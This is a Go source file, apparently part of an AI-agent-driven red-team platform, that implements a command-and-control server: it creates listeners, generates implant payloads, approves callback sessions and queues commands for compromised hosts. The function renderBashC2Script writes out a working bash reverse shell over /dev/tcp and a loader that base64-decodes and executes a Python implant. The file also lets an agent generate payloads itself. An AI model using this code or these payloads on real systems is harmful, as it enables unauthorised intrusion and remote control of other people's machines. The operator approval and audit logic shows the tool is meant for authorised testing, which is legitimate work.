package server

import (
	"context"
	"crypto/rand"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net"
	"net/url"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/Autumn-27/artex/agent"
	c2native "github.com/Autumn-27/artex/c2/native"
	"github.com/Autumn-27/artex/config"
	"github.com/Autumn-27/artex/db"
	"github.com/Autumn-27/artex/listener"
	"github.com/Autumn-27/artex/vault"
)

// 原生 C2 的服务端实现（Agent 工具与 HTTP API 共用）。所有方法都以 taskID
// 作为硬边界：监听器/会话/任务必须属于该任务。

func (s *Server) c2MinAllowedPort() int {
	snap := config.Snapshot()
	if snap != nil {
		if snap.Config.C2.AllowPrivilegedPorts {
			return 1
		}
		if snap.Config.Listener.MinPort > 0 && snap.Config.Listener.MinPort < 1024 {
			return snap.Config.Listener.MinPort
		}
	}
	if os.Geteuid() == 0 {
		return 1
	}
	return 1024
}

func (s *Server) createC2ListenerRow(ctx context.Context, taskID int64, name, bindHost, baseURL, kind string, port int) (*db.C2Listener, error) {
	return s.createC2ListenerWithConfig(ctx, taskID, name, bindHost, baseURL, kind, port, json.RawMessage("{}"))
}

func (s *Server) createC2ListenerWithConfig(ctx context.Context, taskID int64, name, bindHost, baseURL, kind string, port int, cfgRaw json.RawMessage) (*db.C2Listener, error) {
	if s.c2native == nil {
		return nil, errors.New("原生 C2 未初始化")
	}
	if taskID <= 0 {
		return nil, errors.New("task_id 必填")
	}
	var exists bool
	if err := s.m.pg.QueryRow(`SELECT EXISTS(SELECT 1 FROM tasks WHERE id=$1 AND deleted_at IS NULL)`, taskID).Scan(&exists); err != nil || !exists {
		return nil, errors.New("任务不存在或已删除")
	}
	kind = strings.ToLower(strings.TrimSpace(kind))
	if kind == "" {
		kind = "http"
	}
	if kind != "http" && kind != "https" && kind != "tcp" {
		return nil, errors.New("kind 仅支持 http / https / tcp")
	}
	minPort := s.c2MinAllowedPort()
	if port < minPort || port > 65535 {
		return nil, fmt.Errorf("端口必须在 %d-65535 之间", minPort)
	}
	for _, cp := range s.activeControlPorts() {
		if cp > 0 && port == cp {
			return nil, fmt.Errorf("端口 %d 已被控制面占用", port)
		}
	}
	bindHost = strings.TrimSpace(bindHost)
	if bindHost == "" {
		bindHost = "127.0.0.1"
	}
	if !strings.EqualFold(bindHost, "localhost") && net.ParseIP(bindHost) == nil {
		return nil, errors.New("bind_host 必须是合法 IP 地址或 localhost")
	}
	baseURL = strings.TrimRight(strings.TrimSpace(baseURL), "/")
	if kind == "tcp" {
		if s.listeners == nil {
			return nil, errors.New("TCP 监听器未初始化")
		}
		if baseURL == "" {
			baseURL = fmt.Sprintf("tcp://%s:%d", bindHost, port)
		}
	} else {
		if !strings.HasPrefix(baseURL, "http://") && !strings.HasPrefix(baseURL, "https://") {
			return nil, errors.New("base_url 必须是 http(s) 绝对地址")
		}
		if u, err := url.Parse(baseURL); err != nil || u.Host == "" {
			return nil, errors.New("base_url 非法")
		}
	}
	if strings.TrimSpace(name) == "" {
		name = "c2-" + strconv.FormatInt(time.Now().Unix()%100000, 10)
	}
	if len(cfgRaw) == 0 {
		cfgRaw = json.RawMessage("{}")
	}
	parsedCfg := c2native.ParseListenerConfig(cfgRaw)
	if parsedCfg.TLSKeyPEM != "" {
		config.RegisterSecret(parsedCfg.TLSKeyPEM)
	}
	if parsedCfg.ProxyURL != "" {
		config.RegisterSecret(parsedCfg.ProxyURL)
	}
	row := &db.C2Listener{TaskID: taskID, Name: strings.TrimSpace(name), Kind: kind, BindHost: bindHost,
		Port: port, PathToken: c2RandHex(16), BaseURL: baseURL, Status: "stopped", Config: cfgRaw}
	if err := s.m.pg.CreateC2Listener(row); err != nil {
		return nil, err
	}
	if err := s.startC2ListenerRow(ctx, row); err != nil {
		_ = s.m.pg.DeleteC2Listener(row.ID)
		return nil, fmt.Errorf("监听器创建并启动失败（已清理）: %w", err)
	}
	row.Status = "running"
	return row, nil
}

func (s *Server) startC2ListenerRow(ctx context.Context, l *db.C2Listener) error {
	if l == nil {
		return errors.New("监听器不存在")
	}
	if strings.EqualFold(l.Kind, "tcp") {
		if s.listeners == nil {
			return errors.New("TCP 监听器未初始化")
		}
		cfg := c2native.ParseListenerConfig(l.Config)
		_, err := s.listeners.StartWithOptions(listener.StartOptions{
			Name:        c2TCPListenerName(l.ID, l.Name),
			BindHost:    l.BindHost,
			Port:        l.Port,
			MinPort:     s.c2MinAllowedPort(),
			TaskID:      l.TaskID,
			OutputLimit: cfg.MaxOutputBytes,
			TLS:         cfg.TLSCertPEM != "" && cfg.TLSKeyPEM != "",
			TLSCertPEM:  cfg.TLSCertPEM,
			TLSKeyPEM:   cfg.TLSKeyPEM,
		})
		if err != nil {
			return err
		}
		_ = s.m.pg.SetC2ListenerStatus(l.ID, "running")
		_ = s.m.pg.AppendC2Event(db.C2Event{ListenerID: l.ID, Level: "info", Category: "listener",
			Message: fmt.Sprintf("TCP 监听器已启动: %s:%d", l.BindHost, l.Port)})
	} else {
		if err := s.c2native.StartHTTP(ctx, l.ID); err != nil {
			return err
		}
	}
	if s.c2RelayConfig().Mode == "ssh" {
		if terr := s.startRelayTunnel(c2RelayTunnelName(l.ID), l.Port); terr != nil {
			log.Printf("[c2] 监听器 #%d 启动 SSH 中继隧道失败: %v", l.ID, terr)
			_ = s.m.pg.AppendC2Event(db.C2Event{ListenerID: l.ID, Level: "warn", Category: "relay",
				Message: "SSH 中继隧道建立失败: " + terr.Error()})
		}
	}
	return nil
}

func (s *Server) stopC2ListenerRow(ctx context.Context, l *db.C2Listener) error {
	if l == nil {
		return errors.New("监听器不存在")
	}
	stopRelayTunnel(c2RelayTunnelName(l.ID))
	if strings.EqualFold(l.Kind, "tcp") {
		if s.listeners != nil {
			_, _ = s.listeners.Stop(c2TCPListenerName(l.ID, l.Name))
		}
		if err := s.m.pg.SetC2ListenerStatus(l.ID, "stopped"); err != nil {
			return err
		}
		_ = s.m.pg.AppendC2Event(db.C2Event{ListenerID: l.ID, Level: "info", Category: "listener", Message: "TCP 监听器已停止"})
		return nil
	}
	return s.c2native.StopHTTP(ctx, l.ID)
}

func (s *Server) generateC2Payload(ctx context.Context, l *db.C2Listener, osName, format string, ttlMinutes int, actor string) (map[string]any, error) {
	return s.generateC2PayloadWithOpts(ctx, l, osName, format, ttlMinutes, 0, nil, actor)
}

func renderBashC2Script(l *db.C2Listener, params c2native.PayloadParams, cb ConnectBack) (string, error) {
	if strings.EqualFold(l.Kind, "tcp") {
		host := strings.TrimSpace(cb.LHOST)
		if host == "" {
			host = l.BindHost
		}
		port := cb.LPORT
		if port <= 0 {
			port = l.Port
		}
		return fmt.Sprintf("#!/usr/bin/env bash\nset -euo pipefail\nexec bash -i >& /dev/tcp/%s/%d 0>&1\n", host, port), nil
	}
	pyScript, err := c2native.GeneratePayload("linux", "python", params)
	if err != nil {
		return "", err
	}
	b64 := base64.StdEncoding.EncodeToString([]byte(pyScript))
	return fmt.Sprintf("#!/usr/bin/env bash\nset -euo pipefail\nPY_BIN=\"$(command -v python3 || command -v python || true)\"\nif [ -z \"$PY_BIN\" ]; then echo 'missing python3/python' >&2; exit 1; fi\nexec \"$PY_BIN\" -c \"import base64; exec(compile(base64.b64decode('%s').decode('utf-8'), '<c2>', 'exec'))\"\n", b64), nil
}

func (s *Server) generateC2PayloadWithOpts(ctx context.Context, l *db.C2Listener, osName, format string, ttlMinutes, pollSeconds int, jitterPct *int, actor string) (map[string]any, error) {
	if s.vault == nil {
		return nil, errors.New("凭据保险库未初始化，无法生成载荷")
	}
	if l == nil {
		return nil, errors.New("监听器不存在")
	}
	switch strings.ToLower(strings.TrimSpace(osName)) {
	case "windows", "win", "linux", "unix", "macos", "darwin", "":
	default:
		return nil, fmt.Errorf("暂不支持 os=%s（可用 windows/linux）", osName)
	}
	if ttlMinutes == 0 {
		ttlMinutes = 24 * 60
	}
	payloadToken := c2RandHex(24)
	secretBytes := make([]byte, 32)
	if _, err := rand.Read(secretBytes); err != nil {
		return nil, errors.New("生成随机密钥失败")
	}
	secret := base64.StdEncoding.EncodeToString(secretBytes)
	config.RegisterSecret(secret)
	config.RegisterSecret(payloadToken)

	lcfg := c2native.ParseListenerConfig(l.Config)
	params := c2native.PayloadParams{
		BaseURL:      l.BaseURL,
		PathToken:    l.PathToken,
		PayloadToken: payloadToken,
		Secret:       secret,
		PollSeconds:  pollSeconds,
	}
	if jitterPct != nil {
		params.JitterPct = *jitterPct
	}
	params.ApplyListenerConfig(lcfg)
	if strings.EqualFold(l.Kind, "https") && lcfg.TLSCertPEM == "" {
		params.InsecureTLS = true
	}

	var script string
	var err error
	if strings.EqualFold(strings.TrimSpace(format), "bash") {
		cb := s.ResolveConnectBack(l.Port)
		script, err = renderBashC2Script(l, params, cb)
	} else {
		script, err = c2native.GeneratePayload(osName, format, params)
	}
	if err != nil {
		return nil, err
	}

	meta, _ := json.Marshal(map[string]any{"purpose": "c2-payload", "listener_id": l.ID, "host": l.BaseURL})
	credID, err := s.vault.Save(ctx, vault.SaveInput{TaskID: l.TaskID, Kind: "key",
		Username: "c2-payload", Secret: secret, Meta: meta}, actor)
	if err != nil {
		return nil, fmt.Errorf("保存 bootstrap secret 失败: %w", err)
	}
	var exp *time.Time
	if ttlMinutes > 0 {
		t := time.Now().Add(time.Duration(ttlMinutes) * time.Minute)
		exp = &t
	}
	p := &db.C2Payload{ListenerID: l.ID, TokenHash: c2native.TokenHash(payloadToken), SecretRef: credID,
		OS: osName, Format: format, CreatedBy: actor, ExpiresAt: exp}
	if err := s.m.pg.CreateC2Payload(p); err != nil {
		_ = s.vault.Delete(ctx, credID, actor)
		return nil, err
	}
	_ = s.m.pg.AppendC2Event(db.C2Event{ListenerID: l.ID, Level: "info", Category: "payload",
		Message: "生成载荷 #" + strconv.FormatInt(p.ID, 10) + " os=" + osName})
	out := map[string]any{"payload_id": p.ID, "script": script,
		"note": "脚本含 bootstrap secret，只显示这一次；落盘/分发由操作者自行负责"}
	if exp != nil {
		out["expires_at"] = *exp
	}
	return out, nil
}

func (s *Server) c2ListenerOwned(taskID, listenerID int64) (*db.C2Listener, error) {
	l, err := s.m.pg.GetC2Listener(listenerID)
	if err != nil {
		return nil, err
	}
	if l == nil {
		return nil, errors.New("监听器不存在")
	}
	if taskID > 0 && l.TaskID != taskID {
		return nil, errors.New("监听器不属于当前任务")
	}
	return l, nil
}

func (s *Server) c2SessionOwned(taskID, sessionID int64) (*db.C2Session, error) {
	sess, err := s.m.pg.GetC2Session(sessionID)
	if err != nil {
		return nil, err
	}
	if sess == nil {
		return nil, errors.New("C2 会话不存在")
	}
	l, err := s.m.pg.GetC2Listener(sess.ListenerID)
	if err != nil {
		return nil, err
	}
	if l == nil || (taskID > 0 && l.TaskID != taskID) {
		return nil, errors.New("C2 会话不属于当前任务")
	}
	return sess, nil
}

func (s *Server) c2TaskOwned(taskID, taskRowID int64) (*db.C2Task, error) {
	var sessID int64
	if err := s.m.pg.QueryRow(`SELECT session_id FROM c2_tasks WHERE id=$1`, taskRowID).Scan(&sessID); err != nil {
		return nil, errors.New("C2 任务不存在")
	}
	if _, err := s.c2SessionOwned(taskID, sessID); err != nil {
		return nil, err
	}
	var t db.C2Task
	if err := s.m.pg.QueryRow(`SELECT id,session_id,command,status,approval_status,created_at
FROM c2_tasks WHERE id=$1`, taskRowID).Scan(&t.ID, &t.SessionID, &t.Command, &t.Status, &t.ApprovalStatus, &t.CreatedAt); err != nil {
		return nil, err
	}
	return &t, nil
}

// ---- agent.NativeC2Store implementation ----

func (s *Server) C2CreateListener(ctx context.Context, taskID int64, name, bindHost, baseURL string, port int) (*db.C2Listener, error) {
	return s.createC2ListenerRow(ctx, taskID, name, bindHost, baseURL, "http", port)
}

func (s *Server) C2StartListener(ctx context.Context, taskID, listenerID int64) error {
	l, err := s.c2ListenerOwned(taskID, listenerID)
	if err != nil {
		return err
	}
	return s.startC2ListenerRow(ctx, l)
}

func (s *Server) C2StopListener(ctx context.Context, taskID, listenerID int64) error {
	l, err := s.c2ListenerOwned(taskID, listenerID)
	if err != nil {
		return err
	}
	return s.stopC2ListenerRow(ctx, l)
}

func (s *Server) C2GeneratePayload(ctx context.Context, taskID, listenerID int64, osName, format string, ttlMinutes int) (map[string]any, error) {
	l, err := s.c2ListenerOwned(taskID, listenerID)
	if err != nil {
		return nil, err
	}
	return s.generateC2Payload(ctx, l, osName, format, ttlMinutes, "agent")
}

func (s *Server) C2ListListeners(ctx context.Context, taskID int64) ([]db.C2Listener, error) {
	return s.m.pg.ListC2Listeners(taskID)
}

func (s *Server) C2ListSessions(ctx context.Context, taskID, listenerID int64) ([]db.C2Session, error) {
	rows, err := s.m.pg.ListC2Sessions(taskID, listenerID)
	if err != nil {
		return nil, err
	}
	if taskID > 0 && listenerID > 0 {
		if _, err := s.c2ListenerOwned(taskID, listenerID); err != nil {
			return nil, err
		}
	}
	return rows, nil
}

// C2ApproveSession / C2RejectSession 走 manager（内存里有会话密钥与审批标志），
// 事务边界与假回执防护由 db 层的 pending 条件更新保证。
func (s *Server) triggerApprovedC2Chain(taskID int64, sess *db.C2Session) {
	if s == nil || s.m == nil || taskID <= 0 || sess == nil {
		return
	}
	var ts *db.ExplorationStore
	var notify func()
	if t := s.m.ResolveTask(strconv.FormatInt(taskID, 10)); t != nil {
		ts = t.Store
		notify = t.Notify
	}
	agent.RecordApprovedC2SessionAndChain(taskID, sess.ID, sess.SessionID, sess.Host, sess.Username, sess.OS, ts, s.m.Assets(), s.m.PrimitiveStore(), notify)
}

func (s *Server) C2ApproveSession(ctx context.Context, taskID, sessionID int64) error {
	sess, err := s.c2SessionOwned(taskID, sessionID)
	if err != nil {
		return err
	}
	if err := s.c2native.ApproveSession(ctx, sessionID); err != nil {
		return err
	}
	s.triggerApprovedC2Chain(taskID, sess)
	return nil
}

func (s *Server) C2RejectSession(ctx context.Context, taskID, sessionID int64) error {
	if _, err := s.c2SessionOwned(taskID, sessionID); err != nil {
		return err
	}
	return s.c2native.RejectSession(ctx, sessionID)
}

func (s *Server) C2EnqueueTask(ctx context.Context, taskID, sessionID int64, command string, requireApproval bool) (*db.C2Task, error) {
	if _, err := s.c2SessionOwned(taskID, sessionID); err != nil {
		return nil, err
	}
	approval := "approved"
	if requireApproval {
		approval = "required"
	}
	id, err := s.c2native.EnqueueTask(ctx, sessionID, command, approval)
	if err != nil {
		return nil, err
	}
	var t db.C2Task
	err = s.m.pg.QueryRow(`SELECT id,session_id,command,status,approval_status,created_at FROM c2_tasks WHERE id=$1`, id).
		Scan(&t.ID, &t.SessionID, &t.Command, &t.Status, &t.ApprovalStatus, &t.CreatedAt)
	return &t, err
}

func (s *Server) C2ListTasks(ctx context.Context, taskID, sessionID int64) ([]db.C2Task, error) {
	if _, err := s.c2SessionOwned(taskID, sessionID); err != nil {
		return nil, err
	}
	return s.m.pg.ListC2Tasks(sessionID, 200)
}

func (s *Server) C2ApproveTask(ctx context.Context, taskID, taskRowID int64, approve bool) error {
	if _, err := s.c2TaskOwned(taskID, taskRowID); err != nil {
		return err
	}
	if !approve {
		// 与 HTTP 面同一语义：拒绝必须把任务推出 pending 并留事件，
		// 否则 agent 工具拒绝后任务仍留在待办里、还能被再次批准。
		sessID, listenerID, err := s.m.pg.RejectC2Task(taskRowID)
		if errors.Is(err, sql.ErrNoRows) {
			return errors.New("任务不在待审批状态")
		}
		if err != nil {
			return err
		}
		_ = s.m.pg.AppendC2Event(db.C2Event{ListenerID: listenerID, SessionID: sessID,
			Level: "warn", Category: "approval", Message: fmt.Sprintf("任务 #%d 已被拒绝", taskRowID)})
		return nil
	}
	sessID, listenerID, err := s.m.pg.ApproveC2TaskRefs(taskRowID)
	if errors.Is(err, sql.ErrNoRows) {
		return errors.New("任务不在待审批状态")
	}
	if err != nil {
		return err
	}
	// 审批通过与拒绝都要留事件（审计对称）。
	_ = s.m.pg.AppendC2Event(db.C2Event{ListenerID: listenerID, SessionID: sessID,
		Level: "info", Category: "approval", Message: fmt.Sprintf("任务 #%d 已批准", taskRowID)})
	return nil
}

func (s *Server) C2CancelTask(ctx context.Context, taskID, taskRowID int64) error {
	if _, err := s.c2TaskOwned(taskID, taskRowID); err != nil {
		return err
	}
	return s.m.pg.CancelC2Task(taskRowID)
}

func (s *Server) C2ListEvents(ctx context.Context, taskID, listenerID int64) ([]db.C2Event, error) {
	if listenerID > 0 {
		if _, err := s.c2ListenerOwned(taskID, listenerID); err != nil {
			return nil, err
		}
		return s.m.pg.ListC2Events(listenerID, 200)
	}
	// 任务级：SQL 直接按监听器归属过滤（先取全局 500 条再过滤会漏本任务事件）。
	return s.m.pg.ListC2EventsForTask(taskID, 500)
}
